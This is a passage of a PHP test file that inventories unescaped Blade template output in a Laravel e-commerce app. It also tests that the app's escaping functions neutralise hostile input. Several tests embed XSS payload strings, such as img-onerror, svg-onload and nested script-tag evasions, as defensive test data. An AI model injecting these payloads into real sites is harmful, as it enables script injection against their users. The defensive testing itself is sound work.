        'resources/views/testimonial/edit.blade.php :: $cat[\'name\']' => 'E',
        'resources/views/theme_analytic.blade.php :: json_encode($browserarray[\'data\'])' => 'J',
        'resources/views/theme_analytic.blade.php :: json_encode($browserarray[\'label\'])' => 'J',
        'resources/views/theme_analytic.blade.php :: json_encode($chartData[\'data\'])' => 'J',
        'resources/views/theme_analytic.blade.php :: json_encode($chartData[\'label\'])' => 'J',
        'resources/views/theme_analytic.blade.php :: json_encode($chartData[\'unique_data\'])' => 'J',
        'resources/views/theme_analytic.blade.php :: json_encode($devicearray[\'data\'])' => 'J',
        'resources/views/theme_analytic.blade.php :: json_encode($devicearray[\'label\'])' => 'J',
        'resources/views/theme_analytic.blade.php :: json_encode($platformarray[\'data\'])' => 'J',
        'resources/views/theme_analytic.blade.php :: json_encode($platformarray[\'label\'])' => 'J',
        'resources/views/theme_customize/customize.blade.php :: $settings[$json_setting["key"] . "_" . $fields["key"]] ?? ""' => 'T',
        'resources/views/theme_customize/customize.blade.php :: isset($settings[$json_setting[\'key\'] . \'_\' . $fields[\'key\']]) ? $settings[$json_setting[\'key\'] . \'_\' . $fields[\'key\']] : ""' => 'T',
        'resources/views/theme_customize/customize.blade.php :: isset($settings[\'announce_bar_repeater\']) ? $settings[\'announce_bar_repeater\'] : \'\'' => 'T',
        'resources/views/vendor/installer/layouts/master-update.blade.php :: json_encode([\'csrfToken\' => csrf_token()])' => 'J',
        'resources/views/vendor/installer/layouts/master.blade.php :: json_encode([\'csrfToken\' => csrf_token()])' => 'J',
        'themes/greentic/views/components/blog-card.blade.php :: $blog->short_description' => 'R',
        'themes/greentic/views/components/blog-card.blade.php :: $themeSettings[\'blog_button_text\'] ?? __(\'Read More\')' => 'T',
        'themes/greentic/views/components/product-card.blade.php :: \\App\\Models\\Product::ProductcardButton($store->slug, $product)' => 'V',
        'themes/greentic/views/components/product-card.blade.php :: \\App\\Models\\Product::actionLinks( $store, $product)' => 'V',
        'themes/greentic/views/components/product-card.blade.php :: \\App\\Models\\Product::getProductPrice($product, $store)' => 'V',
        'themes/greentic/views/components/product-card.blade.php :: \\App\\Models\\Product::productSalesPage( $store->slug, $product->id, false)' => 'V',
        'themes/greentic/views/components/product-card.blade.php :: storefront_webp_source($product->cover_image_path, \\App\\Support\\Storefront\\StorefrontImageSizes::PRODUCT_CARD, $product->store_id)' => 'E',
        'themes/greentic/views/components/blog-card.blade.php :: storefront_webp_source($blog->cover_image_path, \\App\\Support\\Storefront\\StorefrontImageSizes::BLOG_CARD, $store->id ?? null)' => 'E',
        'themes/greentic/views/components/product-card.blade.php :: strip_tags($product->description)' => 'S',
        'themes/greentic/views/front_end/common/offer.blade.php :: $themeSettings[\'offer_title\'] ?? __(\'Limited Time Offer\')' => 'T',
        'themes/greentic/views/front_end/common/offer.blade.php :: \\App\\Models\\Product::getProductPrice($item, $store)' => 'V',
        'themes/greentic/views/front_end/common/product_slider.blade.php :: \\App\\Models\\Product::ProductcardButton($slug, $product)' => 'V',
        'themes/greentic/views/front_end/common/product_slider.blade.php :: \\App\\Models\\Product::actionLinks( $store, $product)' => 'V',
        'themes/greentic/views/front_end/common/product_slider.blade.php :: \\App\\Models\\Product::getProductPrice($product, $store)' => 'V',
        'themes/greentic/views/front_end/common/product_slider.blade.php :: strip_tags($product->description)' => 'S',
        'themes/greentic/views/front_end/common/sale.blade.php :: $themeSettings[\'more_offer_button\'] ?? __(\'Shop the Sale\')' => 'T',
        'themes/greentic/views/front_end/common/sale.blade.php :: $themeSettings[\'more_offer_content\'] ?? __(\'Get up to 40% off on selected electronics and free shipping on all orders over $100.\')' => 'T',
        'themes/greentic/views/front_end/common/subscribe.blade.php :: $themeSettings[\'newsletter_button_text\'] ?? __(\'Subscribe\')' => 'T',
        'themes/greentic/views/front_end/common/subscribe.blade.php :: $themeSettings[\'newsletter_sub_title\'] ?? __(\'Subscribe to get exclusive offers recipes, and health tips delivered to your inbox.\')' => 'T',
        'themes/greentic/views/front_end/common/subscribe.blade.php :: $themeSettings[\'newsletter_title\'] ?? __(\'Join Our Newsletter\')' => 'T',
        'themes/greentic/views/front_end/layouts/app.blade.php :: $admin_css' => 'C',
        'themes/greentic/views/front_end/layouts/app.blade.php :: $admin_js' => 'C',
        'themes/greentic/views/front_end/layouts/app.blade.php :: $message' => 'F',
        'themes/greentic/views/front_end/layouts/app.blade.php :: $script' => 'C',
        'themes/greentic/views/front_end/layouts/app.blade.php :: metaKeywordSetting($metakeyword ?? null,$metadesc ?? null,$metaimage ?? null,$slug)' => 'E',
        'themes/greentic/views/front_end/partison/footer.blade.php :: $themeSettings[\'footer_description\'] ?? \'\'' => 'T',
        'themes/greentic/views/main_file.blade.php :: $slider_repeater[\'big_text\'] ?? \'\'' => 'T',
        'themes/greentic/views/main_file.blade.php :: $slider_repeater[\'content\'] ?? \'\'' => 'T',
        'themes/greentic/views/main_file.blade.php :: $slider_repeater[\'small_text\'] ?? \'\'' => 'T',
        'themes/greentic/views/main_file.blade.php :: $themeSettings[\'article_title\'] ?? __(\'Latest from Our Blog\')' => 'T',
        'themes/greentic/views/main_file.blade.php :: $themeSettings[\'bestseller_product_title\'] ?? __(\'bestseller product\')' => 'T',
        'themes/greentic/views/main_file.blade.php :: $themeSettings[\'category_title\'] ?? __(\'Product Categories\')' => 'T',
        'themes/greentic/views/main_file.blade.php :: $themeSettings[\'featured_product_title\'] ?? __(\'Featured Product\')' => 'T',
        'themes/greentic/views/main_file.blade.php :: $themeSettings[\'logos_title\'] ?? __(\'Trusted By Leading Brands\')' => 'T',
        'themes/greentic/views/main_file.blade.php :: $themeSettings[\'more_offer_sub_title\'] ?? __(\'Big Deals trending of Week & fresh products\')' => 'T',
        'themes/greentic/views/main_file.blade.php :: $themeSettings[\'testimonial_title\'] ?? __(\'What Our Customers Say\')' => 'T',
        'themes/greentic/views/main_file.blade.php :: $themeSettings[\'top_category_title\'] ?? __(\'Shop Our Collections\')' => 'T',
        /* P03-A-03 / GAP-274 third half, 2026-12-13 -- the THEME HOME PAGES' fixed boxes: a
           category icon, a brand logo and a reviewer avatar. Same disposition and same pin as the
           five cart wraps above: `storefront_webp_source()` percent-encodes each path segment and
           passes the finished URL through `e()`, and its own tests drive a hostile stored directory
           through it. The one thing NEW here is where the paths come from -- `categories`,
           `product_brands` and `testimonials` rather than `products` -- which is a question about
           GENERATION, not about escaping, and is answered by
           `StorefrontImageVariantObserverTest`. */
        'themes/greentic/views/main_file.blade.php :: storefront_webp_source($brand->logo, \\App\\Support\\Storefront\\StorefrontImageSizes::BRAND_LOGO, $brand->store_id ?? null)' => 'E',
        'themes/greentic/views/main_file.blade.php :: storefront_webp_source($category->icon_path, \\App\\Support\\Storefront\\StorefrontImageSizes::CATEGORY_ICON, $category->store_id ?? null)' => 'E',
        'themes/greentic/views/main_file.blade.php :: storefront_webp_source($testimonial->avatar, \\App\\Support\\Storefront\\StorefrontImageSizes::REVIEWER_AVATAR, $testimonial->store_id ?? null)' => 'E',
        'themes/stylique/views/components/blog-card.blade.php :: $blog->short_description' => 'R',
        'themes/stylique/views/components/product-card.blade.php :: \\App\\Models\\Product::ProductcardButton($store->slug, $product)' => 'V',
        'themes/stylique/views/components/product-card.blade.php :: \\App\\Models\\Product::actionLinks( $store, $product)' => 'V',
        'themes/stylique/views/components/product-card.blade.php :: \\App\\Models\\Product::getProductPrice($product, $store)' => 'V',
        'themes/stylique/views/components/product-card.blade.php :: \\App\\Models\\Product::productSalesPage( $store->slug, $product->id, false)' => 'V',
        'themes/stylique/views/components/product-card.blade.php :: storefront_webp_source($product->cover_image_path, \\App\\Support\\Storefront\\StorefrontImageSizes::PRODUCT_CARD, $product->store_id)' => 'E',
        'themes/stylique/views/components/blog-card.blade.php :: storefront_webp_source($blog->cover_image_path, \\App\\Support\\Storefront\\StorefrontImageSizes::BLOG_CARD, $store->id ?? null)' => 'E',
        /*
         * `$admin_css` IS GONE FROM THIS LAYOUT AND ITS ROW IS REMOVED WITH IT -- P01-OWN-12 /
         * owner decision D10. stylique carried TWO `storecss` print sites: `$storecss`, reading
         * the route-resolved store (the row below), and `$admin_css`, reading
         * `GetValueByName('storecss', getCurrentStore())`, which answers for whoever is LOOKING at
         * the page. The second printed a merchant's or the operator's OWN store CSS into whatever
         * storefront they were viewing -- measured -- so it was deleted rather than repaired,
         * because repairing it would have printed the same CSS twice. The remaining `$storecss`
         * row is the same setting, read from the page's store. This census is what noticed: it
         * asserts the site list in BOTH directions, so a removed print has to be accounted for
         * here. greentic and techzonix keep both of their rows -- their single site per name was
         * repaired in place, not removed.
         */
        'themes/stylique/views/front_end/layouts/app.blade.php :: $admin_js' => 'C',
        'themes/stylique/views/front_end/layouts/app.blade.php :: $message' => 'F',
        'themes/stylique/views/front_end/layouts/app.blade.php :: $script' => 'C',
        'themes/stylique/views/front_end/layouts/app.blade.php :: $storecss' => 'C',
        'themes/stylique/views/front_end/layouts/app.blade.php :: metaKeywordSetting($metakeyword ?? null,$metadesc ?? null,$metaimage ?? null,$slug)' => 'E',
        'themes/stylique/views/front_end/pages/bestseller.blade.php :: $themeSettings[\'bestseller_title\'] ?? \'Explore Our Products\'' => 'T',
        'themes/stylique/views/front_end/partison/footer.blade.php :: $themeSettings[\'footer_description\']' => 'T',
        'themes/stylique/views/front_end/partison/header.blade.php :: \\App\\Models\\Wishlist::WishCount()' => 'S',
        'themes/stylique/views/main_file.blade.php :: $slider_repeater[\'big_text\'] ?? __(\'Step Into a World of Effortless Elegance\')' => 'T',
        'themes/stylique/views/main_file.blade.php :: $slider_repeater[\'content\'] ?? __(\'Simple cuts. Solid tones. Elevated basics. Our mens lineup is designed for effortless dressing with a modern edge.\')' => 'T',
        'themes/stylique/views/main_file.blade.php :: $stars' => 'S',
        'themes/stylique/views/main_file.blade.php :: $themeSettings[\'bestseller_title\'] ?? \'Explore Our Products\'' => 'T',
        'themes/stylique/views/main_file.blade.php :: $themeSettings[\'blog_sub_title\'] ?? \'Style tips, trend reports, and fashion inspiration\'' => 'T',
        'themes/stylique/views/main_file.blade.php :: $themeSettings[\'blog_title\'] ?? \'Fashion Blog\'' => 'T',
        'themes/stylique/views/main_file.blade.php :: $themeSettings[\'category_description\'] ?? \'Explore our diverse range of categories to find exactly what you need.\'' => 'T',
        'themes/stylique/views/main_file.blade.php :: $themeSettings[\'category_title\'] ?? \'__("Shop by Category")\'' => 'T',
        'themes/stylique/views/main_file.blade.php :: $themeSettings[\'product_description\'] ?? \'Discover our carefully curated selection of premium fashion items\'' => 'T',
        'themes/stylique/views/main_file.blade.php :: $themeSettings[\'testimonial_sub_title\'] ?? \'Read testimonials from our satisfied customers around the world.\'' => 'T',
        'themes/stylique/views/main_file.blade.php :: $themeSettings[\'testimonial_title\'] ?? \'What Our Customers Say\'' => 'T',
        'themes/stylique/views/main_file.blade.php :: storefront_webp_source($review->avatar, \\App\\Support\\Storefront\\StorefrontImageSizes::REVIEWER_AVATAR, $review->store_id ?? null)' => 'E',
        'themes/techzonix/views/components/blog-card.blade.php :: $blog->short_description' => 'R',
        'themes/techzonix/views/components/blog-card.blade.php :: $themeSettings[\'blog_button_text\'] ?? __(\'Read More\')' => 'T',
        'themes/techzonix/views/components/product-card.blade.php :: \\App\\Models\\Product::ProductcardButton($store->slug, $product)' => 'V',
        'themes/techzonix/views/components/product-card.blade.php :: \\App\\Models\\Product::actionLinks( $store, $product)' => 'V',
        'themes/techzonix/views/components/product-card.blade.php :: \\App\\Models\\Product::getProductPrice ($product, $store)' => 'V',
        'themes/techzonix/views/components/product-card.blade.php :: \\App\\Models\\Product::productSalesPage( $store->slug, $product->id, false)' => 'V',
        'themes/techzonix/views/components/product-card.blade.php :: storefront_webp_source($product->cover_image_path, \\App\\Support\\Storefront\\StorefrontImageSizes::PRODUCT_CARD, $product->store_id)' => 'E',
        'themes/techzonix/views/components/blog-card.blade.php :: storefront_webp_source($blog->cover_image_path, \\App\\Support\\Storefront\\StorefrontImageSizes::BLOG_CARD, $store->id ?? null)' => 'E',
        'themes/techzonix/views/front_end/common/offer.blade.php :: \\App\\Models\\Product::getProductPrice($product, $store)' => 'V',
        'themes/techzonix/views/front_end/common/sale.blade.php :: $themeSettings[\'more_offer_big_text\'] ?? __(\'Summer Sale is Live!\')' => 'T',
        'themes/techzonix/views/front_end/common/sale.blade.php :: $themeSettings[\'more_offer_button\'] ?? __(\'Shop the Sale\')' => 'T',
        'themes/techzonix/views/front_end/common/sale.blade.php :: $themeSettings[\'more_offer_content\'] ?? __(\'Get up to 40% off on selected electronics and free shipping on all orders over $100.\')' => 'T',
        'themes/techzonix/views/front_end/common/service.blade.php :: $service[\'content\'] ?? __(\'On orders over $100\')' => 'T',
        'themes/techzonix/views/front_end/common/service.blade.php :: $service[\'title\'] ?? __(\'Free Shipping\')' => 'T',
        'themes/techzonix/views/front_end/common/subscribe.blade.php :: $themeSettings[\'newsletter_sub_title\'] ?? __(\'Subscribe to our newsletter to get updates on our latest offers and tech news.\')' => 'T',
        'themes/techzonix/views/front_end/common/subscribe.blade.php :: $themeSettings[\'newsletter_title\'] ?? __(\'Stay in the Loop\')' => 'T',
        'themes/techzonix/views/front_end/layouts/app.blade.php :: $admin_css' => 'C',
        'themes/techzonix/views/front_end/layouts/app.blade.php :: $admin_js' => 'C',
        'themes/techzonix/views/front_end/layouts/app.blade.php :: $message' => 'F',
        'themes/techzonix/views/front_end/layouts/app.blade.php :: $script' => 'C',
        'themes/techzonix/views/front_end/layouts/app.blade.php :: metaKeywordSetting($metakeyword ?? null,$metadesc ?? null,$metaimage ?? null,$slug)' => 'E',
        'themes/techzonix/views/front_end/partison/footer.blade.php :: $themeSettings[\'footer_description\'] ?? \'\'' => 'T',
        'themes/techzonix/views/main_file.blade.php :: $slider_repeater[\'big_text\'] ?? \'\'' => 'T',
        'themes/techzonix/views/main_file.blade.php :: $slider_repeater[\'content\'] ?? \'\'' => 'T',
        'themes/techzonix/views/main_file.blade.php :: $themeSettings[\'category_title\'] ?? __(\'Product Categories\')' => 'T',
        'themes/techzonix/views/main_file.blade.php :: $themeSettings[\'collections_title\'] ?? __(\'Our collections\')' => 'T',
        'themes/techzonix/views/main_file.blade.php :: $themeSettings[\'logo_title\'] ?? __(\'Trusted By Leading Brands\')' => 'T',
        'themes/techzonix/views/main_file.blade.php :: $themeSettings[\'product_title\'] ?? __(\'New Arrivals\')' => 'T',
        'themes/techzonix/views/main_file.blade.php :: $themeSettings[\'testimonial_title\'] ?? __(\'What Our Clients Say Sarah Johnson\')' => 'T',
        'themes/techzonix/views/main_file.blade.php :: storefront_webp_source($category->icon_path, \\App\\Support\\Storefront\\StorefrontImageSizes::CATEGORY_ICON_INSET, $category->store_id ?? null)' => 'E',
        'themes/techzonix/views/main_file.blade.php :: storefront_webp_source($testimonial->avatar, \\App\\Support\\Storefront\\StorefrontImageSizes::REVIEWER_AVATAR_LARGE, $testimonial->store_id ?? null)' => 'E',
    ];

    /** The repository root, computed rather than resolved through the container. */
    private function root(): string
    {
        return dirname(__DIR__, 3);
    }

    /** @return callable(string): string */
    private function reader(): callable
    {
        return fn (string $relativePath): string => $this->sourceWithoutComments($relativePath);
    }

    // =============================================================================================
    //  1. PREMISES -- the scanner can find what it exists for, and cannot be fooled by prose
    // =============================================================================================

    public function test_the_scanner_sees_every_spelling_it_exists_for(): void
    {
        $fixture = <<<'BLADE'
        <p>{!! $one !!}</p>
        <p>{!! $two
               . $three !!}</p>
        <!-- {!! $four !!} -->
        <style>x { color: <?= $five ?> }</style>
        <script>var a = <?php echo $six; ?></script>
        <p>{{ $escaped }}</p>
        BLADE;

        $found = array_column(Census::sitesIn('fixture.blade.php', $fixture), 'expr');

        $this->assertSame(['$one', '$two . $three', '$four', '$five', '$six'], $found,
            'the scanner missed a raw-print spelling, or counted an escaped echo. The HTML comment '
            . 'is in the list on purpose: Blade compiles inside one, so `<!-- {!! $x !!} -->` runs.');
    }

    public function test_prose_about_a_raw_print_is_not_a_raw_print(): void
    {
        $fixture = <<<'BLADE'
        {{-- a blade comment mentioning {!! $blade !!} --}}
        @php
            /* a php comment mentioning {!! $php !!} and <?= $short ?> */
            $x = 1;
        @endphp
        <p>{!! $real !!}</p>
        BLADE;

        // Via the stripper the live scan uses, not a private copy of it.
        file_put_contents($tmp = $this->root() . '/storage/logs/j43-census-fixture.blade.php', $fixture);

        try {
            $found = array_column(
                Census::sitesIn('storage/logs/j43-census-fixture.blade.php', $this->sourceWithoutComments('storage/logs/j43-census-fixture.blade.php')),
                'expr'
            );
        } finally {
            @unlink($tmp);
        }

        $this->assertSame(['$real'], $found,
            'the census counted a raw print that only exists in a comment. That is the failure mode '
            . 'CLAUDE.md §3 records eight times, and it happened here: a `/* */` comment in '
            . 'components/ss/chip.blade.php explaining that "{!! !!} carries no injection" was '
            . 'reported as a site with an empty expression.');
    }

    /**
     * The premise of the `Form::`/`Html::` safe shape, which covers 1,883 of the 2,356 sites, so an
     * error here would be the single biggest one available. Executed against the real facade.
     */
    public function test_the_form_builder_escapes_what_it_prints(): void
    {
        $payload = '"><img src=x onerror=alert(1)>';

        $printed = [
            'text value' => (string) \Form::text('name', $payload),
            'textarea body' => (string) \Form::textarea('body', $payload),
            'label title' => (string) \Form::label('name', $payload),
            'select option' => (string) \Form::select('pick', ['1' => $payload], null),
            'an attribute' => (string) \Form::text('name', null, ['data-x' => $payload]),
        ];

        foreach ($printed as $what => $html) {
            $this->assertStringNotContainsString('<img', $html,
                "konekt/html let a payload through in the {$what}, so Census::safeShapes()'s "
                . 'biggest rule is wrong and 1,883 sites are unclassified');
        }

        $this->assertStringContainsString('&lt;img', $printed['textarea body'],
            'premise: the payload reached the output at all');
    }

    /** The premise of disposition `J`: PHP escapes the solidus, so a value cannot close a script. */
    public function test_json_encode_cannot_close_a_script_block(): void
    {
        $encoded = json_encode(['x' => '</script><img src=x onerror=alert(1)>']);

        $this->assertStringNotContainsString('</script>', (string) $encoded,
            'json_encode no longer escapes the solidus by default, so every `J` site in the '
            . 'inventory is a script-block break-out and the disposition is wrong');
        $this->assertStringContainsString('<\\/script>', (string) $encoded, 'premise');
    }

    /**
     * The premise of `Census::safeShapes()`'s entry for
     * `App\Support\Seo\PlatformSiteStructuredData::forCurrentRequest`: the builder prints
     * server-made JSON-LD inside a `<script type="application/ld+json">` element, and its
     * `ENCODING` hex-escapes every HTML-significant character WHEREVER it occurs in DATA, so no
     * byte of data can be one of them and a closing `</script>` cannot form in the payload. Proved
     * with a payload, not promised -- which is why both `PlatformSiteStructuredData` and
     * `UnescapedOutputCensus` cite this test by name.
     */
    public function test_premise_the_platform_structured_data_builder_cannot_emit_markup(): void
    {
        $payload = [
            '@context' => 'https://schema.org',
            '@type' => 'Thing',
            'name' => '</script><img src=x onerror=alert(1)>',
            'desc' => 'all five at once: < > & \' "',
        ];

        $json = (string) json_encode($payload, \App\Support\Seo\PlatformSiteStructuredData::ENCODING);

        /*
         * `<`, `>`, `&` and `'` never appear STRUCTURALLY in JSON, so a raw one can only have come
         * from the data -- assert there is none. `"` is the exception: it is JSON's own string
         * delimiter, so the structural ones legitimately remain and absence cannot be asserted; the
         * data `"` is proved escaped by the `"` premise below instead.
         */
        foreach (['<', '>', '&', "'"] as $char) {
            $this->assertStringNotContainsString($char, $json,
                "the ENCODING let the HTML-significant byte '{$char}' reach the document as itself");
        }

        $this->assertStringNotContainsString('</script>', $json,
            'a closing script tag formed in the DATA, so the JSON-LD block can be broken out of');

        foreach (['\\u003C' => '<', '\\u003E' => '>', '\\u0026' => '&', '\\u0027' => "'", '\\u0022' => '"'] as $escape => $char) {
            $this->assertStringContainsString($escape, $json,
                "premise: the data `{$char}` must be present only as its hex escape {$escape}");
        }

        /*
         * Through the real builder: the ONLY script tags are the structural wrapper render() adds,
         * never any the data smuggled in. One graph in, one opening wrapper and one close out.
         */
        $rendered = \App\Support\Seo\PlatformSiteStructuredData::render([$payload]);

        $this->assertSame(1, substr_count($rendered, '<script type="application/ld+json">'),
            'render() emitted other than exactly one opening wrapper for one graph');
        $this->assertSame(1, substr_count($rendered, '</script>'),
            'the data contributed a second </script>; only the structural close may appear');
    }

    /**
     * The premise of disposition `S` where the expression is `strip_tags(...)`.
     *
     * MEASURED, because the reasoning is not obvious: `strip_tags` removes everything from a `<` to
     * the next `>`, so a `<` can survive only when no `>` follows it in the string -- and such a
     * `<` is never followed by a tag name, because the name would have been eaten with it. It does
     * NOT escape quotes, so this holds in element content (where every `S`/strip_tags site is) and
     * not in an attribute.
     */
    public function test_strip_tags_cannot_leave_a_tag_open(): void
    {
        $corpus = [
            '<img src=x onerror=alert(1)>',
            '<img src=x onerror=alert(1)',
            '<<script>script>alert(1)<</script>/script>',
            '<scr<script>ipt>x</script>',
            'a < b',
            'ends with a bracket <',
            '<svg/onload=alert(1)>',
        ];

        foreach ($corpus as $input) {
            $out = strip_tags($input);

            /*
             * No whitespace is allowed between the bracket and the name, because HTML5's tag-open
             * state only enters a tag name on an ASCII letter, `!`, `/` or `?` IMMEDIATELY after
             * the bracket -- anything else is "invalid-first-character-of-tag-name" and the bracket
             * is emitted as text. The first draft of this assertion allowed `\s*` and failed on
             * `a < b`, which is prose and not a tag.
             */
            $this->assertSame(0, preg_match('/<[a-zA-Z!\/?]/', $out),
                "strip_tags left something that can open a tag: '{$input}' became '{$out}'");
        }
    }

    /**
     * The premise of `Census::scannableFiles()`'s pre-filter: stripping comments cannot CREATE a
     * raw print, so a file whose raw bytes hold none can be skipped without reading it.
     *
     * The pathological case is asserted rather than dismissed, because it is the only way the
     * pre-filter could hide a site.
     */
    public function test_stripping_cannot_create_a_raw_print(): void
    {
        $halves = '{!' . '{{-- a comment between the halves --}}' . '! $x !!}';

        $this->assertSame(0, preg_match('/\{!!|<\?=|<\?php\s+echo\b/i', $halves),
            'premise: the raw bytes of this fixture really do hold no spelling');

        $found = array_column(Census::sitesIn('fixture.blade.php', (string) preg_replace('/\{\{--.*?--\}\}/s', '', $halves)), 'expr');

        $this->assertSame(['$x'], $found,
            'premise: and stripping the comment DOES create one, which is why the case is asserted '
            . 'rather than dismissed');

        /*
         * AND THE LIMITATION IS CLOSED BY MEASUREMENT, not left as a caveat: every file the
         * pre-filter skipped is re-read here with its Blade comments removed, and none of them
         * yields a spelling. A cheap comment regex is used and not the full stripper, because the
         * ten files in question are the ones the full stripper's own guard refuses.
         */
        $skipped = array_values(array_diff(
            Census::bladeFiles($this->root()),
            Census::scannableFiles($this->root())
        ));

        $this->assertNotSame([], $skipped, 'premise: the pre-filter skips something');

        $revealed = [];

        foreach ($skipped as $path) {
            $withoutComments = (string) preg_replace(
                '/\{\{--.*?--\}\}/s',
                '',
                (string) file_get_contents($this->root() . '/' . $path)
            );

            if (preg_match('/\{!!|<\?=|<\?php\s+echo\b/i', $withoutComments) === 1) {
                $revealed[] = $path;
            }
        }

        $this->assertSame([], $revealed,
            'the pre-filter skipped a file whose comment-free source DOES hold a raw print: '
            . implode(', ', $revealed));
    }

    // =============================================================================================
    //  2. THE RATCHET -- both directions
    // =============================================================================================

    public function test_every_raw_print_is_safe_by_shape_or_named_in_the_inventory(): void
    {
        $unclassified = array_keys(array_diff_key(
            Census::unsafeByShape($this->root(), $this->reader()),
            self::INVENTORY
        ));

        $this->assertSame([], $unclassified,
            "these raw prints are new and have no disposition. Read what each one prints and add it "
            . "to INVENTORY with one of the eleven codes -- or, if it prints input, fix it:\n  "
            . implode("\n  ", $unclassified));
    }

    public function test_every_inventory_entry_is_still_a_raw_print(): void
    {
        $gone = array_keys(array_diff_key(
            self::INVENTORY,
            Census::unsafeByShape($this->root(), $this->reader())
        ));

        $this->assertSame([], $gone,
            "these entries no longer print raw -- either the site was fixed or it moved. Delete the "
            . "entry; a census that keeps dead exceptions stops being a census:\n  "
            . implode("\n  ", $gone));
    }

    public function test_every_disposition_used_is_one_of_the_eleven(): void
    {
        $unknown = array_values(array_unique(array_diff(
            array_values(self::INVENTORY),
            array_keys(self::DISPOSITIONS)
        )));

        $this->assertSame([], $unknown, 'an inventory entry carries a code DISPOSITIONS does not define');

        $this->assertSame([], array_keys(array_diff_key(self::NOTES, self::INVENTORY)),
            'a NOTES entry names a site the inventory does not');
    }

    public function test_the_totals_this_file_states_are_the_measured_ones(): void
    {
        $sites = Census::sites($this->root(), $this->reader());
        $unsafe = Census::unsafeByShape($this->root(), $this->reader());

        /*
         * The two figures the docblock quotes. A duplicated figure is only safe if something checks
         * it (CLAUDE.md §4), and these two are quoted three paragraphs above.
         */
        // 1359 -> 1360 ON 2026-12-01, AND IT IS THE SAME REQUIREMENT'S THIRD BLADE FILE.
        // `resources/views/superadmin/support_access_queue.blade.php`, the OPERATOR half of
        // SUPPORT-004/SUPPORT-005 -- the request and approval queue both rows name as the missing
        // piece. CHECKED AND NOT ASSUMED: it holds ZERO raw prints (every interpolation is `{{ }}`,
        // `route()` or `__()`), so `scannableFiles` (497), `sites` (2356), the 377 needing a
        // disposition and the 1979 safe by shape did NOT move -- only the file count. This lane
        // bumped the figure in all four of its places in the same commit, which the two rounds
        // below record as the step that was missed.
        //
        // 1357 -> 1358 -> 1359 ON SUCCESSIVE INTEGRATIONS (2026-11-30, then 2026-12-01). TWICE NOW
        // a merge has added a Blade file and this ratchet is what said so, which is the point of
        // it: the figure is quoted in two documents and a figure nothing checks drifts (CLAUDE.md
        // §4's eleven stale docblocks). This comment is the UNION of two lanes' accounts of the
        // same two moves, kept whole because each records something the other does not.
        //
        // 1358 -> 1359 ON 2026-12-01, and the integrator records the cause as THEIR OWN COMMIT:
        // `ed8e7f501` (SUPPORT-004's navigation entry point) added
        // `resources/views/components/ss/support-access-link.blade.php` and did not bump this
        // figure, so the DEV BRANCH CARRIED A RED RATCHET from that commit until another
        // workstream's focused run reported it; fixed on the dev branch at `fb54cb187`. The figure
        // lives in FOUR places this one test asserts -- this `assertSame`, the `foreach` of
        // figure => meaning below, the class docblock as `1,361`, and the summary table row in
        // `docs/security/J43-OUTPUT-ESCAPING-CENSUS.md` -- and the test names the next one each
        // round, which is worth knowing before moving a figure here. Both lanes reached 1359
        // independently; this merge is additive and lowers nothing.
        //
        // 1357 -> 1358 ON INTEGRATION, 2026-11-30. This test arrived on `ws/p8-j48`, whose base
        // predates the merge of `ws/p9-kyc` (998fa4a71, the J30 consent screen), so the figure was
        // correct on the branch and one short against the integrated tree. The ratchet is what
        // said so.
        //
        // 2,356 -> 2,354 AND 1,979 -> 1,977 ON 2026-12-02, AND THE DIRECTION IS DOWN.
        // `GAP-521` removed two `{!! Form::label('', ...) !!}` sites from
        // `resources/views/product/show.blade.php` -- the captions that LOOKED like the names of
        // its two stock choice sets and, rendering `<label for="">`, named nothing. They are now
        // the `<legend>` of an `x-ss.choice-group`, which is not a raw print.
        // MEASURED, not inferred: both were SAFE BY SHAPE (`Form::`), so `unsafe` is UNCHANGED at
        // 377 and the disposition inventory needs no edit -- blade=1361 scannable=497 sites=2354
        // unsafe=377 safe=1977, read straight out of the census helper. A figure that fell is
        // still a figure that moved, and leaving the ceilings above the measurement would give the
        // ratchet two sites of slack.
        //
        // 1360 -> 1361 ON 2026-12-02, AND IT IS A LANE'S OWN NEW FILE REPORTED BY ITS OWN RUN.
        // `GAP-525` added `resources/views/coupon/partials/spend-rule-guard.blade.php` -- the one
        // shared submit guard for the coupon create and edit forms, which previously carried a copy
        // each -- and the commit that added it did NOT bump this figure, so the branch carried a red
        // ratchet for two commits until the lane's own full Unit run reported it. Exactly the shape
        // this note records twice above, which is the argument for the ratchet in one line.
        // CHECKED, NOT ASSUMED: the partial holds ZERO raw prints. Its only interpolation is a
        // `json_encode()` of the spend rule's client contract inside an attribute, escaped, and its
        // script writes every merchant-visible string with `textContent` rather than innerHTML --
        // deliberately, because the message it prints comes from the translation files. So 497,
        // 2,356, 377 and 1,979 did NOT move.
        //
        // ALL THREE MOVES ARE IN THE SAFE DIRECTION AND ALL WERE CHECKED, NOT ASSUMED:
        // `resources/views/support_access/consent.blade.php` (the J30 consent screen) and
        // `resources/views/components/ss/support-access-link.blade.php` (the entry point for it,
        // whose only interpolations are `route()` and `__()` inside attributes, all escaped) each
        // hold ZERO raw prints. That is why `scannableFiles` (497), `sites` (2356), the 377
        // needing a disposition, the 1979 safe by shape and the whole disposition distribution did
        // NOT move. A new Blade file carrying a raw print would have moved all three, and the
        // inventory-completeness test above would have named it.
        /* 1361 -> 1370 on 2026-12-02 at INTEGRATION, and the delta is the reason a lane cannot
           own this number. NINE new Blade files from two lanes merged the same day: EIGHT vendored
           payment-view overrides (`J196`) and ONE product-form partial (`J61`). The product lane
           specified the edit as "1361 -> 1362, only this one number" and was right about its OWN
           branch and wrong about the merged tree -- the same shape as CLAUDE.md's rule that a
           correction must address the FULL drift and not just its own contribution. None of the
           THREE OF THE NINE DO HOLD A RAW PRINT, so `scannableFiles` moves too: 497 -> 500.
           `resources/views/vendor/campaigns/payment/{Powertranz,nmi}.blade.php` each print
           `Form::close()` -- inherited verbatim from the vendored view each one forks, not written
           here -- and `resources/views/product/partials/business-type-template.blade.php` reaches
           the pre-filter without surviving comment stripping. The integrator's first draft of this
           note asserted that the other four figures had NOT moved, which was a claim made without
           measuring, inside the comment warning against exactly that; the figures below are what
           this file's own assertions reported. What protects here is not the counts but
           `test_every_raw_print_is_safe_by_shape_or_named_in_the_inventory`, which is green in both
           directions -- so no site arrived without a disposition. Measured: `sites` 2354 -> 2356,
           which is exactly those two `Form::close()` prints, and the 377 needing a disposition did
           NOT move, so both new sites are safe BY SHAPE and safe-by-shape goes 1977 -> 1979.
           FOUR MORE BLADE FILES AND NONE HOLDS A RAW PRINT. **MY FIRST NOTE SAID THEY "ARRIVED LATER ON
